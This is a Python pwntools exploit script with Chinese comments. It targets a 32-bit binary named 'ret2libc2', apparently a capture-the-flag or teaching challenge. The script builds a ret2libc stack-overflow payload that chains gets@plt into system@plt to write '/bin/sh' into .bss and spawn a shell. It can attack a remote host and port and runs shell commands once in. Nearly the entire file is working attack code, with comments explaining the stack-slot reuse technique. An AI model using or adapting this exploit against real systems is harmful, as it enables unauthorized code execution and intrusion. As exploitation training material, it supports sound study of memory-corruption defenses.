#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ret2libc2 方案二（栈槽复用法）—— 不需要额外 gadget，让 gets 的参数槽恰好当 system 的返回地址。

栈布局（低地址 -> 高地址）：
    [padding 112B]
    [gets@plt] [system@plt] [buf2] [buf2]

    gets 以 [esp+4] = buf2 为参数把 "/bin/sh" 读入 .bss；
    gets 的返回地址就是紧跟其后的 system@plt，于是 gets 一返回就进入 system；
    此时 [esp] = buf2（被 system 当作“返回地址”，system 执行 execve 后不会返回），
    [esp+4] = buf2 正好是 system 的第 1 个参数。

    该方案与方案一相比少用一个 pop 指令，但对“system 不会返回”这一点有依赖；
    若目标函数会正常返回，则必须使用方案一/堆栈平衡类 gadget。

运行前提：python3 + pwntools；32 位运行库。
用法：python3 exp_ret2libc2_v2_reuse.py
"""
from pathlib import Path
import os
import sys
import time

from pwn import *

HERE = Path(__file__).resolve().parent
BIN = HERE / "ret2libc2"

context.clear(arch="i386")
context.log_level = os.environ.get("LOG", "info")

OFFSET = 112
BUF2 = 0x0804A080


def start():
    if args.REMOTE:
        return remote(args.HOST or "127.0.0.1", int(args.PORT or 9999))
    return process(str(BIN), cwd=str(HERE))


def get_shell(io):
    time.sleep(1.0)  # 等待目标真正进入 shell，避免把后续命令送进上一次 gets 的缓冲区
    if args.INTERACTIVE:
        io.interactive()
        return
    cmd = args.CMD or "id; whoami; pwd"
    io.sendline(cmd.encode() + b"; echo __PWNED__; exit")
    # 看到标记就立即停止接收，避免目标继续阻塞（有些题拿 shell 后主程序还在 read）
    out = b""
    while True:
        try:
            chunk = io.recv(timeout=3)
        except EOFError:
            break
        if not chunk:
            break
        out += chunk
        if b"__PWNED__" in out:
            break
    sys.stdout.write(out.decode(errors="replace"))
    if b"__PWNED__" not in out:
        log.failure("未拿到 shell（未观察到 __PWNED__ 标记）")
        sys.exit(1)
    log.success("成功拿到 shell，命令回显如上")


def main():
    elf = ELF(str(BIN), checksec=False)
    gets_plt = elf.plt["gets"]
    system_plt = elf.plt["system"]
    log.info(f"gets@plt={hex(gets_plt)} system@plt={hex(system_plt)} buf2={hex(BUF2)}")

    payload = flat(
        b"A" * OFFSET,
        gets_plt,      # 返回地址 -> gets
        system_plt,    # gets 的返回地址 -> system（同时充当 gets 之后的控制流）
        BUF2,          # gets 的参数 = 写入地址；返回后成为 system 的假返回地址
        BUF2,          # system 的参数 1（buf2 中已写入 "/bin/sh"）
    )
    assert b"\n" not in payload

    io = start()
    io.recvuntil(b"What do you think ?")
    io.sendline(payload)
    io.sendline(b"/bin/sh")
    get_shell(io)


if __name__ == "__main__":
    main()
